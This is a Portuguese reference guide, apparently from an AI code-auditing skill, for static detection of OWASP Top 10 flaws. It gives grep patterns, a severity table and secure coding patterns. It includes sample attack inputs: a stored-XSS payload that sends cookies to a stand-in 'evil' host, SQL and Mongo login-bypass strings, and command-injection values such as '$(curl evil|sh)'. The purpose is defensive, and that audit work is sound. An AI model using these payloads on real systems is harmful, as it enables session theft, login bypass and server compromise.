# Código (SAST) — OWASP Top 10 + injeções

> Consultado por: auditor-dados. Fonte: estudo-base 04 (OWASP API Security Top 10 2023 citado) + OWASP Top 10:2021, OWASP Cheat Sheet Series (XSS Prevention, DOM XSS, SQL Injection Prevention, Injection Prevention, OS Command Injection Defense, Deserialization), CWE Top 25 (CWE-79, 89, 78, 943, 502, 918, 22). Complementa `ai-vibe-coding.md` itens 8, 9, 19, 20 (referenciados por número, não repetidos). Numeração A01–A10 = edição 2021 (a usada pelo auditor); a edição 2025 reorganiza categorias — mapear pelo nome do problema, não só pelo número.

## Princípio operacional

**Todo dado que vem de fora (formulário, login, URL, header, cookie, JSON, arquivo, webhook, resposta de IA) é hostil até prova em contrário.** Injeção acontece quando esse dado é *misturado* com código: vira SQL, vira comando do sistema, vira HTML/JS no navegador. A defesa não é "limpar" a entrada com regex — é **manter dado e código separados**: query parametrizada, array de argumentos, escape no ponto de saída conforme o contexto (HTML, atributo, URL, JS).

**Limite desta análise:** o SAST aqui é estático — ele aponta **suspeita** (um sink perigoso alimentado por algo que *parece* vir do usuário). **A confirmação dinâmica** ("o script colocado no campo de login realmente executa?") é feita pelo **MODO C** da skill: `references/testes-ativos.md` + `scripts/testar-ataques.py`, que envia payloads controlados contra ambiente autorizado. Todo achado de injeção/XSS sem confirmação dinâmica sai marcado `suspeita — confirmar no MODO C`.

## Respondendo "a skill pega script colocado em campo de login/formulário?"

Sim, em duas camadas: (1) **estática (aqui)** — rastreia o campo (`req.body.email`, `formData.get('nome')`, `request.form[...]`) até onde ele é exibido ou consultado e acusa se cai em sink perigoso sem escape/parametrização; (2) **dinâmica (MODO C)** — injeta `<script>`, `"><img src=x onerror=...>`, `' OR '1'='1`, `{"$ne":null}` e verifica a resposta. Os três cenários clássicos:
- **XSS refletido:** login devolve "Usuário `<valor digitado>` não encontrado" sem escape → script roda na hora para quem clicar num link preparado.
- **XSS armazenado:** campo "nome" do cadastro/contato salva `<img src=x onerror=fetch('//evil?c='+document.cookie)>` e o painel admin exibe → roda no navegador do **administrador** (blind XSS — o atacante nunca vê a tela, mas rouba a sessão do admin).
- **Injeção no login:** senha `' OR '1'='1' --` (SQL) ou `{"$ne": null}` (Mongo) → entra sem saber a senha.

## O que procurar no código

### XSS — sinks perigosos (CWE-79)
```bash
grep -rnE 'dangerouslySetInnerHTML|\.innerHTML\s*=|\.outerHTML\s*=|insertAdjacentHTML|document\.write(ln)?\(' src/
grep -rnE 'v-html=|\{@html |\[innerHTML\]|bypassSecurityTrust(Html|Url|Script)' src/      # Vue, Svelte, Angular
grep -rnE '\{!!.*!!\}|\|\s*safe\b|mark_safe\(|Markup\(|autoescape\s+(off|false)' .         # Blade, Jinja, Django, Flask
grep -rnE '<%-|\{\{\{[^}]+\}\}\}|html_safe|raw\(' .                                         # EJS, Handlebars, Rails
grep -rnE '\.(html|append|prepend|after|before)\(\s*[a-zA-Z_$]' src/                         # jQuery com variável
grep -rnE '\beval\(|new Function\(|set(Timeout|Interval)\(\s*["`'"'"']' src/              # JS executando string
grep -rnE 'href=\{[^}]*\}|location(\.href)?\s*=\s*[a-zA-Z_$]|window\.open\(' src/          # javascript: URL / redirect
grep -rnE 'addEventListener\(\s*["'"'"']message' src/                                       # postMessage sem checar origin
```
**Fontes DOM** (XSS baseado em DOM, que nunca passa pelo servidor): `location.hash`, `location.search`, `URLSearchParams`, `document.referrer`, `window.name`, `event.data` de `postMessage`, `localStorage`. Fonte DOM chegando em sink acima = DOM XSS.
**Href com `javascript:`:** `<a href={user.site}>` aceita `javascript:alert(1)`. React escapa texto, mas **não** protege `dangerouslySetInnerHTML` e só avisa/bloqueia `javascript:` conforme a versão — não confiar; validar esquema (`https:`/`mailto:`) por allow-list.
**Markdown e conteúdo de IA:** `marked`/`markdown-it` com `html: true` e saída de LLM renderizada como HTML também são sinks.

### SQL injection (CWE-89)
```bash
grep -rnE '(query|execute|raw|exec)\(\s*[`"'"'"'].*(\$\{|\+\s*[a-zA-Z_])' src/     # template string/concatenação
grep -rnE '\$queryRawUnsafe|\$executeRawUnsafe|sequelize\.query\(`|knex\.raw\(`' src/
grep -rnE 'f"(SELECT|INSERT|UPDATE|DELETE)|"%s".*%|\.format\(.*(SELECT|WHERE)' --include=*.py .
grep -rnE '\.rpc\(|\.or\(`|\.filter\(`' src/        # Supabase: filtros montados com string do usuário
```
Inclui `ORDER BY ${coluna}` e nome de tabela vindo do usuário (parametrização não cobre identificador → allow-list).

### NoSQL injection (CWE-943) — bypass de login do Mongo
```js
// VULNERÁVEL: body JSON {"email":"admin@x.com","password":{"$ne":null}}  → acha o admin sem senha
const user = await User.findOne({ email: req.body.email, password: req.body.password })
// Também via query string: ?password[$ne]=x  (parsers como qs viram objeto)
```
```bash
grep -rnE 'find(One)?\(\s*\{[^}]*req\.(body|query|params)' src/      # objeto do usuário direto no filtro
grep -rnE '\$where|\$function|mapReduce|\$accumulator' src/           # JS executado no servidor do banco
grep -rnE '\$regex.*req\.' src/                                       # regex do usuário: enumeração + ReDoS
```
Operadores perigosos vindos de JSON: `$ne`, `$gt`, `$gte`, `$lt`, `$in`, `$nin`, `$regex`, `$exists`, `$where`, `$expr`. Senha nunca deveria ser comparada no filtro — buscar por email e comparar hash com `bcrypt.compare`/`argon2.verify` (ver ITEM 2 sobre não fazer auth própria).

### Command injection (CWE-78)
```bash
grep -rnE 'child_process|exec\(|execSync\(|spawn\([^)]*shell:\s*true' src/
grep -rnE 'os\.system|os\.popen|subprocess\.[a-z_]+\(.*shell\s*=\s*True|commands\.getoutput' --include=*.py .
grep -rnE 'shell_exec|system\(|passthru|proc_open|popen|`\$' --include=*.php .
grep -rnE 'Runtime\.getRuntime\(\)\.exec|ProcessBuilder' --include=*.java .
```
Alerta quando o comando é string com input (`exec(\`convert ${file} out.png\`)`) — `; rm -rf /`, `$(curl evil|sh)`, `` `id` `` executam.

### Outras injeções e A08
`yaml.load(` sem `SafeLoader`, `pickle.loads`, `marshal`, `unserialize(` (PHP), `ObjectInputStream`, `node-serialize` (A08, CWE-502); `render_template_string(` / `Template(user)` (SSTI); `path.join(base, req.*)` sem normalizar (path traversal, CWE-22); `fetch(req.body.url)`/`axios.get(userUrl)` (SSRF, CWE-918); parser XML com entidades externas ligadas (XXE).

## Checks com severidade (OWASP Top 10 — passar pelos 10 sempre; se não se aplica, dizer por quê)

| Cat. | Check | Severidade |
|---|---|---|
| A01 Broken Access Control | Endpoint sem authz; IDOR (`/users/:id`, `/orders/:id` sem checar dono); permissão só na UI (ITEM 19); sem RLS (ITEM 9) | **CRÍTICO** |
| A02 Cryptographic Failures | MD5/SHA1/SHA256 puro para senha; segredo/PII em texto puro; sem TLS interno | **CRÍTICO** |
| A03 Injection | SQL/NoSQL/command/LDAP com input concatenado (ITEM 8) | **CRÍTICO** |
| A03 Injection (XSS) | Input do usuário em sink perigoso sem escape/sanitização — armazenado ou em painel admin | **CRÍTICO** |
| A03 Injection (XSS) | Refletido ou DOM em página pública sem sessão sensível | **ALTO** |
| A04 Insecure Design | Lógica de negócio burlável: cupom sem uso único, preço/total vindo do cliente, quantidade negativa, pular etapa do checkout → regras detalhadas em `references/pagamentos.md` (família Produto) | **ALTO** (CRÍTICO se envolve dinheiro) / VALIDAÇÃO HUMANA |
| A05 Misconfiguration | `debug=True`/`NODE_ENV=development` em prod, stack trace na resposta, `X-Powered-By`, CSP ausente | **MÉDIO** |
| A06 Vulnerable Components | → `references/dependencias.md` | conforme lá |
| A07 Auth Failures | Sessão não rotacionada após login (fixation), sem rate limit no login, enumeração de usuário pela mensagem de erro | **ALTO** |
| A08 Integrity | `eval` em JSON, `pickle`/`unserialize` de dado externo, update/CDN sem integridade (SRI) | **CRÍTICO** |
| A09 Logging Failures | Ação privilegiada sem audit log (ITEM 20) → `references/logs.md` | **ALTO** |
| A10 SSRF | Request a URL do usuário sem allow-list (acessa `169.254.169.254`, rede interna) | **CRÍTICO** |

## Padrão correto

```js
// SQL — parametrizado (pg / Prisma tagged template já parametriza)
await db.query('SELECT * FROM users WHERE email = $1', [email])
await prisma.$queryRaw`SELECT * FROM users WHERE email = ${email}`      // nunca $queryRawUnsafe
// Mongo — forçar tipo e bloquear operadores
const email = String(req.body.email), password = String(req.body.password)   // ou zod: z.string().email()
mongoose.set('sanitizeFilter', true)            // + express-mongo-sanitize para remover chaves com $ e .
const user = await User.findOne({ email }); const ok = user && await bcrypt.compare(password, user.hash)
// Comando — sem shell, argumentos em array
execFile('convert', [inputPath, 'out.png'])     // Python: subprocess.run(['convert', p, 'out.png'], shell=False)
// HTML — escapar por padrão; quando precisar de HTML do usuário, sanitizar
<p>{comentario}</p>                              // React escapa
<div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(html) }} />
const safeHref = /^(https?:|mailto:)/i.test(url) ? url : '#'
```
Camadas extras contra XSS: cookie de sessão `HttpOnly; Secure; SameSite`; **CSP** sem `unsafe-inline`/`unsafe-eval` (nonce); Trusted Types onde suportado; `X-Content-Type-Options: nosniff`.

## Antipadrões

- "Sanitizar" com regex que remove `<script>` — `<img onerror>`, `<svg onload>`, `javascript:` passam
- Escapar na **entrada** e salvar escapado (quebra dados e esquece outros contextos); escape é na **saída**
- Confiar que o ORM protege tudo e usar `raw`/`Unsafe` "só nessa query"
- Passar `req.body` inteiro como filtro do Mongo ou como `data` de update (mass assignment)
- Validação só no front-end (o atacante chama a API direto)
- Mensagem de login diferente para "usuário não existe" vs "senha errada"
- Tratar saída de LLM como confiável e renderizar como HTML/Markdown com HTML ligado

## Como explicar ao usuário leigo

- **XSS** [quando alguém escreve um código num campo do site — nome, comentário, login — e o site, em vez de mostrar como texto, *executa* esse código no navegador de quem abre a página]. É como um formulário de papel onde alguém escreve "ao ler isso, entregue as chaves do cofre" — e o funcionário obedece em vez de só ler.
- **Armazenado vs refletido** [armazenado fica salvo e atinge todo mundo que abre a tela, inclusive você no painel; refletido só atinge quem clica num link preparado]. Um é bilhete colado no mural; o outro é bilhete entregue em mãos.
- **SQL/NoSQL injection** [o atacante digita um pedaço de comando no campo e o banco de dados obedece]. É responder "qualquer senha serve" no campo senha — e o porteiro aceitar.
- **Command injection** [o texto digitado vira comando no computador do servidor]. É ditar o endereço da entrega e, junto, "e depois abra o cofre".
- **Insecure Design** [o código funciona, mas a regra do negócio deixa brecha]. Ex.: o cupom de 50% pode ser usado infinitas vezes, ou o preço vem do navegador do comprador.
- **Análise estática vs teste ativo** [estática lê o código e aponta "aqui parece perigoso"; o teste ativo (MODO C) tenta de verdade, de forma controlada]. Um é o engenheiro olhando a planta; o outro é o teste de impacto do carro.

## Fontes

- OWASP Top 10:2021 (A01–A10) e OWASP Top 10:2025 (reorganização de categorias)
- OWASP Cheat Sheets: Cross Site Scripting Prevention, DOM based XSS Prevention, SQL Injection Prevention, Query Parameterization, Injection Prevention, OS Command Injection Defense, Deserialization, SSRF Prevention, Content Security Policy
- OWASP WSTG — Testing for NoSQL Injection (operadores `$ne`/`$gt`/`$where`)
- MITRE CWE Top 25 — CWE-79, CWE-89, CWE-78, CWE-943, CWE-502, CWE-918, CWE-22
- Docs: React (`dangerouslySetInnerHTML`), Vue (`v-html`), Angular (DomSanitizer), Laravel Blade, Jinja2 autoescape, Mongoose `sanitizeFilter`, DOMPurify, Prisma raw queries
- `references/ai-vibe-coding.md` itens 2, 8, 9, 19, 20; `references/pagamentos.md`; `references/testes-ativos.md` + `scripts/testar-ataques.py` (MODO C)
